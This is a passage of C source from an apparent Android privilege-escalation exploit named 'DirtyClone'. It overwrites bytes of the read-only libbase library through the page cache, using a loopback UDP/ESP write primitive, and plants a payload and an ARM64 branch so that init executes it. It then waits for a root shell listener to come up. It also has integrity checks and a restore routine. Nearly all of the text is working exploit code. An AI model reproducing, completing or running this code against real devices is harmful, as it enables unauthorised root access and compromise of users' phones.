    if (cave_ps > 0 && (cave_page == hook_page || need_isolated_cave)) {
        static const char *fallbacks[] = {
            "_ZN13CapturedStdFd5ResetEv",
            "_ZN7android4base17WriteStringToFileERKNSt3__112basic_stringIcNS1_11char_traitsIcEENS1_9allocatorIcEEEES9_jjjb",
            "_ZN7android4base27ReceiveFileDescriptorVectorENS0_11borrowed_fdEPvmmPNSt3__16vectorINS0_14unique_fd_implINS0_13DefaultCloserEEENS3_9allocatorIS7_EEEE"
        };
        const char *selected = NULL;
        for (size_t i = 0; i < sizeof(fallbacks) / sizeof(fallbacks[0]); i++) {
            off_t alt_off = 0;
            size_t alt_size = 0;
            uint64_t alt_va = 0;
            if (find_elf_symbol_offset(fd, fallbacks[i], &alt_off,
                                       &alt_size, &alt_va) != 0) continue;
            if (skip_aarch64_landing_pad(fd, &alt_off, &alt_size, &alt_va) != 0)
                continue;
            off_t alt_page = alt_off & ~(off_t)(cave_ps - 1);
            size_t alt_tail = (size_t)(cave_ps - (alt_off - alt_page));
            if (alt_page == hook_page || alt_tail < (size_t)final_size ||
                alt_size < (size_t)final_size) continue;
            cave_off = alt_off;
            cave_size = alt_size;
            cave_va = alt_va;
            cave_page = alt_page;
            selected = fallbacks[i];
            need_isolated_cave = 0;
            break;
        }
        if (selected) {
            log_append("gro: isolated cave %s off=0x%lx va=0x%llx size=%zu\n",
                       selected, (long)cave_off,
                       (unsigned long long)cave_va, cave_size);
        } else {
            log_append("gro: no isolated cold cave available; keeping InitLogging cave\n");
        }
    }
    if (need_isolated_cave || (size_t)final_size > cave_size) {
        log_append("gro: no cave fits payload (%d > %zu)\n", final_size, cave_size);
        close(fd); free(payload); free(core);
        return (*env)->NewStringUTF(env, g_log);
    }
    log_append("gro: hook off=0x%lx va=0x%llx cave off=0x%lx va=0x%llx size=%zu payload=%d\n",
               (long)hook_off, (unsigned long long)hook_va,
               (long)cave_off, (unsigned long long)cave_va, cave_size, final_size);

    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) {
        log_append("gro: socket: %s\n", strerror(errno));
        close(fd); free(payload); free(core);
        return (*env)->NewStringUTF(env, g_log);
    }
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    dst.sin_port = htons((uint16_t)encapPort);
    dst.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (connect(sock, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        log_append("gro: connect: %s\n", strerror(errno));
        close(sock); close(fd); free(payload); free(core);
        return (*env)->NewStringUTF(env, g_log);
    }

    /* Capture the original bytes of both page tails we are about to dirty. */
    {
        long ps = sysconf(_SC_PAGESIZE);
        off_t cpage = cave_off & ~(off_t)(ps - 1);
        int clen = (int)(ps - (cave_off - cpage));
        free(g_gro_saved);
        g_gro_saved_len = 0;
        g_gro_saved_off = -1;
        g_gro_saved = malloc((size_t)clen);
        if (g_gro_saved) {
            if (pread(fd, g_gro_saved, (size_t)clen, cave_off) != clen) {
                free(g_gro_saved); g_gro_saved = NULL;
            } else {
                g_gro_saved_len = clen;
                g_gro_saved_off = cave_off;
                snprintf(g_gro_saved_path, sizeof(g_gro_saved_path), "%s", libbase);
            }
        }
        log_append("gro: restore point %d bytes at 0x%lx\n", clen, (long)cave_off);

        off_t hpage = hook_off & ~(off_t)(ps - 1);
        int hlen = (int)(ps - (hook_off - hpage));
        free(g_gro_hook_saved);
        g_gro_hook_saved_len = 0;
        g_gro_hook_saved_off = -1;
        g_gro_hook_saved = malloc((size_t)hlen);
        if (g_gro_hook_saved) {
            if (pread(fd, g_gro_hook_saved, (size_t)hlen, hook_off) != hlen) {
                free(g_gro_hook_saved); g_gro_hook_saved = NULL;
            } else {
                g_gro_hook_saved_len = hlen;
                g_gro_hook_saved_off = hook_off;
                log_append("gro: hook restore point %d bytes at 0x%lx\n", hlen, (long)hook_off);
            }
        }

    }

    int fails = 0;
    for (int i = 0; i < final_size; i++) {
        int r = gro_write_byte(fd, sock, (int)cave_off + i, payload[i], ++seq);
        if (r < 0) { fails++; if (fails > 8) break; }
        usleep(g_gro_delay_us);
    }
    /* Moto's GRO/page-cache path leaves the remainder of the supplied page
     * dirty after a short tail write.  Fill the rest of the saved cave page
     * with its original bytes before the init hook can execute.  The final
     * entry branch is written afterward, so the only live change is the
     * intended payload plus the four-byte dispatch branch. */
    int page_fill = 0;
    if (g_gro_saved && g_gro_saved_len > final_size) {
        for (int i = final_size; i < g_gro_saved_len; i++) {
            int r = gro_write_byte(fd, sock, (int)cave_off + i,
                                   g_gro_saved[i], ++seq);
            if (r < 0) { fails++; if (fails > 8) break; }
            page_fill++;
            usleep(g_gro_delay_us);
        }
    }
    log_append("gro: body written (%d bytes) + page fill (%d bytes, %d failures)\n",
               final_size, page_fill, fails);

    uint32_t branch = encode_arm64_b((int32_t)((int64_t)cave_va - (int64_t)hook_va));
    uint8_t b[4];
    memcpy(b, &branch, 4);
    for (int i = 0; i < 4; i++) {
        if (gro_write_byte(fd, sock, (int)hook_off + i, b[i], ++seq) < 0) fails++;
        usleep(g_gro_delay_us);
    }
    log_append("gro: entry branch 0x%08x at 0x%lx\n", branch, (long)hook_off);

    /* The entry write can disturb the remainder of its page on this target.
     * Repair the bytes after the four-byte branch immediately, in ascending
     * order, so each tail write only affects bytes that are repaired later. */
    int hook_repair = 0;
    {
        /* The entry write can dirty the remainder of the hook page even when
         * the relay body lives on a different page.  Always repair that page
         * from its own snapshot; skipping this for an isolated cave leaves
         * arbitrary page-cache bytes in libbase and can later kill init. */
        long repair_ps = sysconf(_SC_PAGESIZE);
        off_t repair_page = hook_off & ~(off_t)(repair_ps - 1);
        off_t repair_end = repair_page + repair_ps;
        for (off_t repair_off = hook_off + 4; repair_off < repair_end; repair_off++) {
            unsigned char desired = 0;
            if (g_gro_hook_saved && repair_off >= hook_off &&
                repair_off - hook_off < g_gro_hook_saved_len) {
                desired = g_gro_hook_saved[repair_off - hook_off];
            } else {
                fails++;
                break;
            }
            if (gro_write_byte(fd, sock, (int)repair_off, desired, ++seq) < 0) {
                fails++;
                if (fails > 8) break;
            }
            hook_repair++;
            usleep(g_gro_delay_us);
        }
    }
    log_append("gro: hook tail repair %d bytes (%d failures)\n",
               hook_repair, fails);

    usleep(200000);
    uint8_t got[4] = {0};
    uint8_t body[4] = {0};
    (void)pread(fd, got, 4, hook_off);
    (void)pread(fd, body, 4, cave_off);
    log_append("gro: verify hook=%02x%02x%02x%02x body=%02x%02x%02x%02x\n",
               got[0], got[1], got[2], got[3], body[0], body[1], body[2], body[3]);

    /* Verify the complete cave page before allowing init to execute it.  The
     * Moto failure lands in ShouldLog, which is outside the intended payload
     * but on the same page.  A byte-level check distinguishes a bad relay
     * control flow from a writer that dirties an unintended part of the page. */
    int page_mismatches = -1;
    int hook_page_mismatches = -1;
    if (g_gro_saved && g_gro_saved_len > 0 && cave_off >= 0) {
        uint8_t page_now[4096];
        int check_len = g_gro_saved_len > (int)sizeof(page_now)
                ? (int)sizeof(page_now) : g_gro_saved_len;
        int mismatches = 0;
        int first_mismatch = -1;
        if (pread(fd, page_now, (size_t)check_len, cave_off) == (ssize_t)check_len) {
            for (int i = 0; i < check_len; i++) {
                uint8_t expected = g_gro_saved[i];
                if (i < final_size) expected = payload[i];
                if (cave_page == hook_page &&
                    (off_t)i == hook_off - cave_off && i + 4 <= check_len) {
                    expected = b[0];
                } else if (cave_page == hook_page &&
                           (off_t)i == hook_off - cave_off + 1 && i + 3 <= check_len) {
                    expected = b[1];
                } else if (cave_page == hook_page &&
                           (off_t)i == hook_off - cave_off + 2 && i + 2 <= check_len) {
                    expected = b[2];
                } else if (cave_page == hook_page &&
                           (off_t)i == hook_off - cave_off + 3 && i + 1 <= check_len) {
                    expected = b[3];
                }
                if (page_now[i] != expected) {
                    if (first_mismatch < 0) first_mismatch = i;
                    mismatches++;
                }
            }
            page_mismatches = mismatches;
            log_append("gro: cave page integrity mismatches=%d first=0x%x\n",
                       mismatches, first_mismatch < 0 ? 0 : first_mismatch);
            if (first_mismatch >= 0) {
                int p = first_mismatch;
                if (p + 3 < check_len) {
                    log_append("gro: mismatch bytes got=%02x%02x%02x%02x expected=%02x%02x%02x%02x\n",
                               page_now[p], page_now[p + 1], page_now[p + 2], page_now[p + 3],
                               (p < final_size ? payload[p] : g_gro_saved[p]),
                               (p + 1 < final_size ? payload[p + 1] : g_gro_saved[p + 1]),
                               (p + 2 < final_size ? payload[p + 2] : g_gro_saved[p + 2]),
                               (p + 3 < final_size ? payload[p + 3] : g_gro_saved[p + 3]));
                } else {
                    log_append("gro: first mismatch at tail byte 0x%x got=%02x\n",
                               p, page_now[p]);
                }
            }
        }
    }

    /* Verify the hook page separately.  When the relay cave is isolated, the
     * cave-page check above cannot detect collateral damage from the entry
     * write or its repair pass on the hook page. */
    if (g_gro_hook_saved && g_gro_hook_saved_len > 0 && hook_off >= 0) {
        uint8_t hook_now[4096];
        int check_len = g_gro_hook_saved_len > (int)sizeof(hook_now)
                ? (int)sizeof(hook_now) : g_gro_hook_saved_len;
        int mismatches = 0;
        if (pread(fd, hook_now, (size_t)check_len, hook_off) == (ssize_t)check_len) {
            for (int i = 0; i < check_len; i++) {
                uint8_t expected = i < 4 ? b[i] : g_gro_hook_saved[i];
                if (hook_now[i] != expected) mismatches++;
            }
            hook_page_mismatches = mismatches;
            log_append("gro: hook page integrity mismatches=%d\n", mismatches);
        }
    }

    if (memcmp(got, b, 4) != 0 ||
        (page_mismatches >= 0 && page_mismatches != 0) ||
        (hook_page_mismatches >= 0 && hook_page_mismatches != 0)) {
        log_append("gro: refusing init trigger because page integrity is not clean\n");
        close(sock);
        close(fd);
        free(payload);
        free(core);
        return (*env)->NewStringUTF(env, g_log);
    }

    trigger_init_reap();
    /* The listener is the readiness barrier.  Once it accepts a probe, the
     * exec child has completed and restoring the transient code page is safe.
     * A bounded timeout is still important: a failed child must not leave a
     * modified libbase page behind. */
    usleep(250000);
    int shell_ready = wait_for_shell_listener(5000);
    int entry_written = (memcmp(got, b, 4) == 0);
    log_append("gro: shell listener=%s\n",
               shell_ready == 0 ? "ready" : "timeout");
    if (entry_written && shell_ready == 0) {
        log_append("gro: triggered init; entry LIVE\n");
    } else if (entry_written) {
        log_append("gro: triggered init; entry WAIT_TIMEOUT\n");
    } else {
        log_append("gro: triggered init; entry NOT WRITTEN\n");
    }

    close(sock);
    close(fd);
    free(payload);
    free(core);
    return (*env)->NewStringUTF(env, g_log);
}

/* Restore the bytes DirtyClone overwrote.  A fresh AEAD SA may be used: the
 * writer only needs the key and the SPI, not the original transform.
 *
 * Order: remove the branch in ~LogMessage first (so nothing jumps into the
 * cave), then rebuild the rest of that page tail, then rebuild the cave's page
 * tail.  Each range is written ascending; the last write of a page tail has no
 * tail left to scramble. */
JNIEXPORT jstring JNICALL
Java_com_dirty_clone_Native_nativeGroRestore(
    JNIEnv *env, jclass clazz, jint encapPort, jint spiValue, jint seqStart)
{
    (void)clazz;
    char out[256];
    if (!g_gro_saved || !g_gro_hook_saved || g_gro_saved_off < 0 ||
        g_gro_hook_saved_off < 0) {
        return (*env)->NewStringUTF(env, "gro restore: no restore point");
    }
    int fd = open(g_gro_saved_path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        snprintf(out, sizeof(out), "gro restore: open: %s", strerror(errno));
        return (*env)->NewStringUTF(env, out);
    }
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) {
        close(fd);
        return (*env)->NewStringUTF(env, "gro restore: socket failed");
    }
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    dst.sin_port = htons((uint16_t)encapPort);
    dst.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (connect(sock, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        close(sock); close(fd);
        return (*env)->NewStringUTF(env, "gro restore: connect failed");
    }

    g_gro_spi = (uint32_t)spiValue;
    uint32_t seq = (uint32_t)seqStart;
    int fails = 0;

    /* 1. ~LogMessage page tail (removes the branch first, then the body) */
    for (int i = 0; i < g_gro_hook_saved_len; i++) {
        if (gro_write_byte(fd, sock, (int)g_gro_hook_saved_off + i,
                           g_gro_hook_saved[i], ++seq) < 0) fails++;
        usleep(g_gro_delay_us);
    }

    /* 2. cave page tail */
    for (int i = 0; i < g_gro_saved_len; i++) {
        if (gro_write_byte(fd, sock, (int)g_gro_saved_off + i,
                           g_gro_saved[i], ++seq) < 0) fails++;
        usleep(g_gro_delay_us);
    }

    usleep(150000);
    uint8_t got[4] = {0};
    (void)pread(fd, got, 4, g_gro_hook_saved_off);
    int clean = memcmp(got, g_gro_hook_saved, 4) == 0;
    snprintf(out, sizeof(out), "gro restore: %d bytes, %d failures, entry=%s",
             g_gro_hook_saved_len + g_gro_saved_len, fails,
             clean ? "clean" : "MISMATCH");
    if (clean) {
        free(g_gro_hook_saved); g_gro_hook_saved = NULL;
        free(g_gro_saved); g_gro_saved = NULL;
    }
    close(sock);
    close(fd);
    return (*env)->NewStringUTF(env, out);
}
